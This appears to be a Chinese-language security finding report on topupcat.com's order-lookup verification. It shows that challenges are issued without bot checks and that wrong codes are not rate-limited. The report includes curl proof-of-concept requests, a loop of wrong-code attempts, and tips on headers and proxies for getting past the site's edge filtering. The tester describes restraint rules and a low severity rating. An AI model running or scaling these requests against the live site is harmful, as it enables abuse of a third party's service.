# 充值猫 Topup：查单验证码链的两处控制缺口（签发侧无人机校验 + 校验侧无尝试上限）

## 0. 前置条件
- 目标：https://topupcat.com（Cloudflare 前置，但业务 API 正常回应用层 JSON）
- 零账号、零 Cookie、零 Authorization、**无需 Turnstile token**（前端 lookup 请求体根本不含该字段）
- 必须直连：`curl --noproxy '*'`；python 用 `requests` 时 `proxies={'http':None,'https':None}` 或 `trust_env=False`
- 请求头按前端：`Origin: https://topupcat.com`、`Referer: https://topupcat.com/zh-cn/lookup`、桌面浏览器 UA
- 取证纪律：只用 example.com / example.invalid 等保留域或不存在测试域，不向真实第三方邮箱发码；串行 ≥3.2s，单邮箱 ≤3 次、总发码 ≤5 次；不做 6/8 位码枚举

## 1. 签发侧：任意邮箱零人机校验即拿到 challenge
```bash
T=https://topupcat.com
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

curl -sk --noproxy '*' -X POST "$T/api/orders/lookup" \
  -H "User-Agent: $UA" \
  -H "Origin: $T" -H "Referer: $T/zh-cn/lookup" \
  -H 'Content-Type: application/json' \
  --data-binary '{"email":"probe20261111a@example.com","order_no_last4":"AB12"}' \
  -w '\n[%{http_code} %{size_download}B]\n'
```
命中判据（HTTP 200，body 长度 119B）：
```json
{"challenge_id":"GRTvwT7U5LSv7T6LmpIO39gc8A83e3GcIOaWKkkHnbY","expires_in":600,"message":"如果邮箱与订单信息匹配，我们会发送验证码，请检查邮箱。"}
```
- 换不存在域名邮箱（如 `probe20261111c@zz-nonexist-topupcat-test.invalid`）同样 200/119B 并签发新 challenge → 签发不依赖任何订单/域名存在性，响应字节与真实邮箱案例完全一致（**无订单存在性 oracle**）
- 阴性对照：`{"email":"abc@"}` → HTTP 422、121B、`{"detail":[{"type":"value_error","loc":["body","email"],"msg":"Value error, 邮箱格式不正确","input":"abc@"}]}` —— 唯一差分只来自邮箱语法，证明 200 类不是 WAF/边缘伪造的统一响应
- 前端证据：`main.js` 中 `P.post("/api/orders/lookup",{email,order_no_last4})` 不含 turnstile_token；同文件 `P.post("/api/member/login/request",{email,turnstile_token})` 带该字段 → **登录面强制人机校验，查单面未挂**

## 2. 校验侧：同一 challenge 连错 5 次无锁定、无计数、不作废
```bash
CH='GRTvwT7U5LSv7T6LmpIO39gc8A83e3GcIOaWKkkHnbY'   # 上一步签发的自有 challenge
for c in 00000000 11111111 22222222 33333333 44444444; do
  curl -sk --noproxy '*' -X POST "$T/api/orders/lookup/verify" \
    -H "User-Agent: $UA" -H "Origin: $T" -H 'Content-Type: application/json' \
    --data-binary "{\"challenge_id\":\"$CH\",\"code\":\"$c\"}" \
    -w ' [%{http_code} %{size_download}B]\n'
  sleep 3.2
done
```
判据：每次均 HTTP 400、28B、`{"detail":"验证码无效或已过期，请重新申请"}`；第 5 次与第 1 次逐字节一致，**无 429、无 Retry-After、无锁定提示、无 challenge 作废提示**。

不可区分性对照（各打 1 次，均 400/28B 同文案）：
- 伪造 challenge：43 个 `A`（`AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA`）+ `00000000`
- 已过期 challenge：约 1 小时前签发（`expires_in=600` 早已超时）
- 另一自有 challenge 错码

→ 服务端不泄露 challenge 存在性/过期状态，也没有任何尝试计数暴露；该 400 文案是唯一响应，不能作为枚举 oracle。

## 3. 影响边界与定级
- challenge TTL 600s；code 为 8 位纯数字（10^8）；实测单请求约 0.45s。未做频率压测，故按 **low**：核心是「签发侧无人工校验 + 校验侧无次数上限/无作废」的控制缺口，不是已证明的账户接管。
- 仅证实「任意邮箱可无校验申请 challenge」；**未**证实「任意邮箱真实收到验证码邮件」（无收信通道）。
- 同一链路上的登录面（`/api/member/login/request`）确实带 turnstile_token，可作为「本站其它入口有校验」的对照，说明不是全站都没接入。

## 4. 失败时的常见原因（假阴性排查）
1. 走了本机/平台 mitm 代理 → 得到 Cloudflare 挑战页或 TLS EOF；必须 `--noproxy '*'` / `trust_env=False`
2. 漏带 `Origin`/`Referer` 或 UA 为空 → 被边缘按浏览器指纹拦，返回非 119B
3. challenge 已过 600s TTL → verify 仍回同一 400/28B（这正是不可区分性的一部分，不代表样例失败）
4. 把「400 验证码无效」误判为 challenge 不存在；必须先用 lookup 拿新 challenge 做基线
5. 用同一个邮箱高频申请 → 本次实测无 429，但换目标/IP 后可能触发边缘限速；先做 1 发基线再放量

## 5. 证伪条件
若同一 challenge 继续尝试时出现 429 / 锁定 / challenge 失效提示，或 lookup 在无 token 时被 CF 挑战页（403 `cf-mitigated: challenge`）拦截，则上述结论不成立。本次 5 次均未出现。